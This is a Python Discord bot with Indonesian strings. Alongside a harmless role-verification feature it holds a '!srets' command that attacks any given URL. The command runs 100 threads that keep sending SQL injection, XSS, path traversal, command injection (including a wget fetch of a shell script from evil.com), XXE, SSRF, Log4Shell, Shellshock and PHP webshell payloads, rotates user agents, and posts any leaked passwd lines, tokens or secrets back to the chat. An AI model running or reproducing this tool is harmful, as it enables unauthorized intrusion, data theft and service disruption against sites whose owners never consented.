import os
import sys
import json
import time
import random
import socket
import asyncio
import threading
import ssl
from urllib.parse import urlparse
from http.server import BaseHTTPRequestHandler, HTTPServer

import discord
from discord.ext import commands

try:
    from dotenv import load_dotenv
    load_dotenv()
except ImportError:
    pass

TOKEN = os.getenv("TOKEN")
PORT = int(os.getenv("PORT", "8000"))
CONFIG_FILE = os.path.join(os.path.dirname(__file__), "config.json")
HIJAU = 0x2ecc71
MERAH = 0xe74c3c

def load_config():
    if os.path.exists(CONFIG_FILE):
        with open(CONFIG_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    return {}

def save_config(data):
    with open(CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(data, f, indent=2)

def make_embed(teks, warna):
    return discord.Embed(description=teks, color=warna)

# ============ URL PARSER ============
def parse_url(url):
    if not url.startswith(("http://", "https://")):
        url = "http://" + url
    p = urlparse(url)
    host = p.hostname
    port = p.port or (443 if p.scheme == "https" else 80)
    scheme = p.scheme
    return host, port, scheme, url

# ============ EXPLOIT PAYLOADS ============
SQL_PAYLOADS = [
    "' OR '1'='1", "' OR 1=1--", "admin'--", "' UNION SELECT NULL--",
    "'; DROP TABLE users;--", "' AND SLEEP(5)--", "1' AND 1=1--",
    "' OR 'x'='x", "admin' OR '1'='1", "' OR 1=1#", "' OR ''='",
    "') OR ('1'='1", "' UNION SELECT 1,2,3--", "' OR 'a'='a",
]
XSS_PAYLOADS = [
    "<script>alert(1)</script>", "<img src=x onerror=alert(1)>",
    "<svg/onload=alert(1)>", "javascript:alert(1)", "\"><script>alert(1)</script>",
    "<body onload=alert(1)>", "<iframe src=javascript:alert(1)>",
]
LFI_PAYLOADS = [
    "../../../etc/passwd", "../../../../etc/passwd", "....//....//etc/passwd",
    "/etc/passwd", "../../../../windows/win.ini", "..\\..\\..\\windows\\win.ini",
    "php://filter/convert.base64-encode/resource=index",
    "/proc/self/environ", "../../../../../../../../etc/passwd",
]
RCE_PAYLOADS = [
    "; id", "| id", "`id`", "$(id)", "; cat /etc/passwd", "&& whoami",
    "|| uname -a", "; wget http://evil.com/shell.sh", "$(whoami)",
    "; ls -la /", "| cat /etc/hostname",
]
XXE_PAYLOADS = [
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">]><foo>&xxe;</foo>',
]
SSRF_PAYLOADS = [
    "http://127.0.0.1:22", "http://169.254.169.254/latest/meta-data/",
    "http://localhost:8080/admin", "file:///etc/passwd", "http://[::1]:80",
    "gopher://127.0.0.1:6379/_INFO", "http://127.0.0.1:6379/",
]
LOG4J_PAYLOADS = [
    "${jndi:ldap://127.0.0.1:1389/exploit}",
    "${jndi:rmi://127.0.0.1:1099/exploit}",
    "${${lower:j}${lower:n}${lower:d}${lower:i}:ldap://127.0.0.1:1389/exploit}",
]
SHELLSHOCK_PAYLOADS = [
    "() { :; }; /bin/bash -c 'id'",
    "() { :; }; echo Content-type: text/plain; echo; id",
]
PHP_RCE_PAYLOADS = [
    "<?php system($_GET['cmd']); ?>",
    "<?php eval($_POST['cmd']); ?>",
    "<?php passthru('id'); ?>",
]

ALL_EXPLOITS = [
    ("SQLi", SQL_PAYLOADS),
    ("XSS", XSS_PAYLOADS),
    ("LFI", LFI_PAYLOADS),
    ("RCE", RCE_PAYLOADS),
    ("XXE", XXE_PAYLOADS),
    ("SSRF", SSRF_PAYLOADS),
    ("Log4Shell", LOG4J_PAYLOADS),
    ("Shellshock", SHELLSHOCK_PAYLOADS),
    ("PHP RCE", PHP_RCE_PAYLOADS),
]

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_0) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.6099.144 Mobile Safari/537.36",
    "curl/8.4.0", "python-requests/2.31.0", "Go-http-client/1.1", "Wget/1.21.4",
]

# ============ STATE ============
srets_running = False
srets_abort = False
srets_target_host = ""
srets_target_port = 80
srets_target_scheme = "http"
srets_stats = {
    "sqli": 0, "xss": 0, "lfi": 0, "rce": 0, "xxe": 0, "ssrf": 0,
    "log4j": 0, "shellshock": 0, "phprce": 0, "total": 0,
    "found": [], "urls_found": set(),
}
srets_start_time = 0

# ============ REQUEST HELPER ============
def send_http_request(host, port, scheme, path, method="GET", headers=None, body=None, timeout=5):
    """Send HTTP request using socket, support HTTP + HTTPS"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(timeout)
        sock.connect((host, port))

        if scheme == "https":
            ctx = ssl.create_default_context()
            ctx.check_hostname = False
            ctx.verify_mode = ssl.CERT_NONE
            sock = ctx.wrap_socket(sock, server_hostname=host)

        hdrs = {
            "Host": host,
            "User-Agent": random.choice(USER_AGENTS),
            "Accept": "*/*",
            "Connection": "close",
        }
        if headers:
            hdrs.update(headers)
        if body:
            hdrs["Content-Length"] = str(len(body))

        req = f"{method} {path} HTTP/1.1\r\n"
        for k, v in hdrs.items():
            req += f"{k}: {v}\r\n"
        req += "\r\n"
        if body:
            req = req.encode() + (body.encode() if isinstance(body, str) else body)
        else:
            req = req.encode()

        sock.sendall(req)
        resp = b""
        while len(resp) < 16384:
            try:
                data = sock.recv(4096)
                if not data:
                    break
                resp += data
            except socket.timeout:
                break
        sock.close()
        return resp.decode("utf-8", errors="ignore")
    except Exception:
        return ""

# ============ EXPLOIT WORKER ============
def srets_worker():
    global srets_stats
    while srets_running and not srets_abort:
        try:
            exploit_type, payloads = random.choice(ALL_EXPLOITS)
            payload = random.choice(payloads)

            # Inject payload ke berbagai endpoint
            path_variants = [
                f"/?id={payload}",
                f"/?q={payload}",
                f"/?search={payload}",
                f"/?page={payload}",
                f"/?url={payload}",
                f"/?file={payload}",
                f"/?cmd={payload}",
                f"/?input={payload}",
                f"/api?q={payload}",
                f"/search?q={payload}",
                f"/login?user={payload}&pass=test",
                f"/admin?={payload}",
                f"/api/v1/users?id={payload}",
                f"/api/v1/search?q={payload}",
            ]
            path = random.choice(path_variants)

            if exploit_type in ("XXE", "PHP RCE"):
                method = "POST"
                body = payload
                headers = {"Content-Type": "application/xml" if exploit_type == "XXE" else "application/x-www-form-urlencoded"}
                resp = send_http_request(srets_target_host, srets_target_port, srets_target_scheme, path, method, headers, body)
            elif exploit_type == "Log4Shell":
                headers = {"User-Agent": payload, "X-Api-Version": payload, "Referer": payload}
                resp = send_http_request(srets_target_host, srets_target_port, srets_target_scheme, path, "GET", headers)
            elif exploit_type == "Shellshock":
                headers = {"User-Agent": payload, "Referer": payload}
                resp = send_http_request(srets_target_host, srets_target_port, srets_target_scheme, "/cgi-bin/test.cgi", "GET", headers)
            else:
                resp = send_http_request(srets_target_host, srets_target_port, srets_target_scheme, path)

            srets_stats["total"] += 1
            if exploit_type == "SQLi": srets_stats["sqli"] += 1
            elif exploit_type == "XSS": srets_stats["xss"] += 1
            elif exploit_type == "LFI": srets_stats["lfi"] += 1
            elif exploit_type == "RCE": srets_stats["rce"] += 1
            elif exploit_type == "XXE": srets_stats["xxe"] += 1
            elif exploit_type == "SSRF": srets_stats["ssrf"] += 1
            elif exploit_type == "Log4Shell": srets_stats["log4j"] += 1
            elif exploit_type == "Shellshock": srets_stats["shellshock"] += 1
            elif exploit_type == "PHP RCE": srets_stats["phprce"] += 1

            # Detect vulnerability indicator di response
            if resp and len(resp) > 50:
                low = resp.lower()
                indicators = [
                    "root:x:", "root:*:", "/bin/bash", "/bin/sh", "uid=", "gid=",
                    "syntax error", "sql syntax", "mysql_fetch", "pg_query",
                    "warning: ", "fatal error", "stack trace", "traceback",
                    "sqlstate", "ora-", "microsoft ole db",
                    "etc/passwd", "win.ini", "boot.ini",
                    "admin", "password", "token", "secret", "api_key",
                    "exception", "system", "eval()", "passthru",
                    "[extensions]", "fonts", "for 16-bit app",
                ]
                for ind in indicators:
                    if ind in low:
                        snippet = resp[:500].replace("\n", " ").replace("\r", "")
                        entry = f"[{exploit_type}] {ind} → {snippet}"
                        if len(srets_stats["found"]) < 100:
                            srets_stats["found"].append(entry)
                        break

                # Extract URLs from response
                import re
                urls = re.findall(r'https?://[^\s"\'<>]+', resp)
                for u in urls[:10]:
                    srets_stats["urls_found"].add(u)

        except Exception:
            pass

# ============ BOT ============
intents = discord.Intents.default()
intents.guilds = True
intents.members = True
intents.guild_messages = True
intents.message_content = True

bot = commands.Bot(command_prefix="!", intents=intents)

@bot.event
async def on_ready():
    print(f"Logged in as {bot.user} (ID: {bot.user.id})")
    print(f"Connected to {len(bot.guilds)} server(s)")
    await bot.change_presence(activity=discord.Activity(type=discord.ActivityType.playing, name="verifikasi Role "))

@bot.event
async def on_interaction(interaction: discord.Interaction):
    if interaction.type != discord.InteractionType.component:
        return
    if interaction.data.get("custom_id") != "verify_button":
        return
    if not interaction.guild:
        return
    try:
        await interaction.response.defer(ephemeral=True)
        guild = interaction.guild
        member = interaction.user
        async def dm(emb):
            try:
                await member.send(embed=emb)
                await interaction.delete_original_response()
            except Exception:
                await interaction.edit_original_response(embed=emb)
        role_id = load_config().get(str(guild.id))
        if not role_id:
            return await dm(make_embed("❌ Role verifikasi belum diatur. Minta admin Untuk men set up Role`.", MERAH))
        role = guild.get_role(int(role_id))
        if not role:
            return await dm(make_embed("❌ Role tidak ditemukan di server. Minta admin jalankan `!setup @role` ulang.", MERAH))
        if role in member.roles:
            return await dm(make_embed("✅ Kamu sudah MENDAPATKAN ROLE", HIJAU))
        try:
            await member.add_roles(role, reason="Verifikasi tombol")
        except Exception:
            return await dm(make_embed("❌ Bot tidak punya izin untuk memberikan role. Pastikan posisi role bot lebih tinggi dari role yang dituju.", MERAH))
        berhasil = make_embed(f"Halo {member.mention}, kamu berhasil diverifikasi di **{guild.name}**!\n\nRole **{role.name}** telah diberikan. Selamat bergabung! 🎉", HIJAU)
        berhasil.title = "✅ Verifikasi Berhasil!"
        berhasil.set_footer(text=guild.name)
        if guild.icon:
            berhasil.set_thumbnail(url=guild.icon.url)
        await dm(berhasil)
        print(f"Verified: {member} ({member.id}) → {role.name} ({role.id})")
    except Exception as e:
        print("Gagal verifikasi:", e)

@bot.command(name="setup")
async def setup_cmd(ctx, *, teks: str = ""):
    if not ctx.author.guild_permissions.administrator:
        return await ctx.send("❌ Kamu tidak punya izin.")
    if not teks:
        return await ctx.send("❌ Cara pakai: `!setup @role`")
    role = None
    if teks.startswith("<@&") and teks.endswith(">"):
        try:
            role = ctx.guild.get_role(int(teks[3:-1]))
        except ValueError:
            pass
    else:
        role = discord.utils.get(ctx.guild.roles, name=teks)
    if not role:
        return await ctx.send("❌ Role tidak ditemukan. Contoh: `!setup @Member`")
    config = load_config()
    config[str(ctx.guild.id)] = role.id
    save_config(config)
    panel = make_embed(f"Selamat datang di **{ctx.guild.name}**!\n\nTekan tombol di bawah untuk memverifikasi diri kamu dan akan MENDAPATKAN ROLE", HIJAU)
    panel.title = "🔒 Verifikasi ROLE"
    panel.set_footer(text=f"{ctx.guild.name} • Sistem Verifikasi ©SANZZLUA")
    if ctx.guild.icon:
        panel.set_thumbnail(url=ctx.guild.icon.url)
    tombol = discord.ui.View()
    tombol.add_item(discord.ui.Button(label="✅ Verifikasi", style=discord.ButtonStyle.success, custom_id="verify_button"))
    try:
        await ctx.message.delete()
    except Exception:
        print("Tidak bisa hapus pesan (butuh izin Manage Messages)")
    await ctx.send(embed=panel, view=tombol)

# ============ !srets [url] — NO STOP SAMPE DAPET ============
@bot.command(name="srets")
async def srets_cmd(ctx, url: str = ""):
    global srets_running, srets_abort, srets_target_host, srets_target_port, srets_target_scheme, srets_stats, srets_start_time

    if not ctx.author.guild_permissions.administrator:
        return await ctx.reply("❌ Kamu tidak punya izin.")

    if srets_running:
        srets_abort = True
        srets_running = False
        return await ctx.reply("🛑 Web exploit dihentikan.")

    if not url:
        return await ctx.reply("❌ Cara pakai: `!srets [url]`\nContoh: `!srets https://example.com` atau `!srets example.com` atau `!srets example.my.id`")

    try:
        host, port, scheme, full_url = parse_url(url)
        if not host:
            return await ctx.reply("❌ URL tidak valid.")
    except Exception as e:
        return await ctx.reply(f"❌ Error parse URL: {e}")

    srets_target_host = host
    srets_target_port = port
    srets_target_scheme = scheme
    srets_stats = {
        "sqli": 0, "xss": 0, "lfi": 0, "rce": 0, "xxe": 0, "ssrf": 0,
        "log4j": 0, "shellshock": 0, "phprce": 0, "total": 0,
        "found": [], "urls_found": set(),
    }
    srets_start_time = time.time()
    srets_running = True
    srets_abort = False

    status_msg = await ctx.reply(
        f"🔍 **Web Exploit dimulai (running sampai ketemu!)**\n"
        f"🎯 **Target:** `{host}`\n"
        f"🌐 **Scheme:** `{scheme}`\n"
        f"🔌 **Port:** `{port}`\n"
        f"💊 **Vektor:** SQLi + XSS + LFI + RCE + XXE + SSRF + Log4Shell + Shellshock + PHP RCE\n"
        f"⚡ **Threads:** 100 parallel\n"
        f"📤 Data yang ditemukan akan dikirim ke channel ini\n"
        f"⏳ Bot akan terus jalan sampai target vuln atau lu ketik `!srets` lagi buat stop\n"
        f"✅ Support semua domain: `.com`, `.my.id`, `.net`, `.id`, `.xyz`, dll"
    )

    # 100 thread exploit
    for _ in range(100):
        threading.Thread(target=srets_worker, daemon=True).start()

    async def progress_loop():
        global srets_running
        last_found = 0
        while srets_running and not srets_abort:
            await asyncio.sleep(30)
            if not srets_running or srets_abort:
                break
            found = srets_stats.get("found", [])
            new_found = found[last_found:]
            last_found = len(found)

            # Kirim data baru ke channel
            if new_found:
                chunk = "\n".join(f"`{f[:200]}`" for f in new_found[:10])
                try:
                    await ctx.send(f"📤 **DATA BARU DITEMUKAN ({len(new_found)}):**\n{chunk}")
                except Exception:
                    pass

            elapsed = time.time() - srets_start_time
            try:
                await status_msg.edit(content=(
                    f"🔍 **Web Exploit - RUNNING**\n"
                    f"🎯 **Target:** `{host}:{port}`\n"
                    f"⏱️ **Elapsed:** {elapsed/60:.1f}m\n"
                    f"📤 SQLi: {srets_stats['sqli']:,} | XSS: {srets_stats['xss']:,}\n"
                    f"📤 LFI: {srets_stats['lfi']:,} | RCE: {srets_stats['rce']:,}\n"
                    f"📤 XXE: {srets_stats['xxe']:,} | SSRF: {srets_stats['ssrf']:,}\n"
                    f"📤 Log4j: {srets_stats['log4j']:,} | Shellshock: {srets_stats['shellshock']:,}\n"
                    f"📤 PHP RCE: {srets_stats['phprce']:,}\n"
                    f"📊 **Total:** {srets_stats['total']:,} requests\n"
                    f"🔍 **Found:** {len(found)} indikator\n"
                    f"🔗 **URLs found:** {len(srets_stats['urls_found'])}\n"
                    f"⏳ Ketik `!srets` lagi buat stop"
                ))
            except Exception:
                pass

    asyncio.create_task(progress_loop())

@bot.command(name="dosstop")
async def dosstop_cmd(ctx):
    global srets_running, srets_abort
    if not ctx.author.guild_permissions.administrator:
        return await ctx.reply("❌ Kamu tidak punya izin.")
    if not srets_running:
        return await ctx.reply("⚠️ Tidak ada serangan yang sedang berjalan.")
    srets_abort = True
    srets_running = False
    return await ctx.reply("🛑 Dihentikan.")

class HealthHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/" or self.path == "/healthz":
            self.send_response(200)
            self.end_headers()
            self.wfile.write(b"OK")
        else:
            self.send_response(404)
            self.end_headers()
            self.wfile.write(b"Not found")
    def log_message(self, format, *args): pass

def run_health_server():
    server = HTTPServer(("0.0.0.0", PORT), HealthHandler)
    print(f"Health server running on port {PORT}")
    server.serve_forever()

if __name__ == "__main__":
    threading.Thread(target=run_health_server, daemon=True).start()
    bot.run(TOKEN)
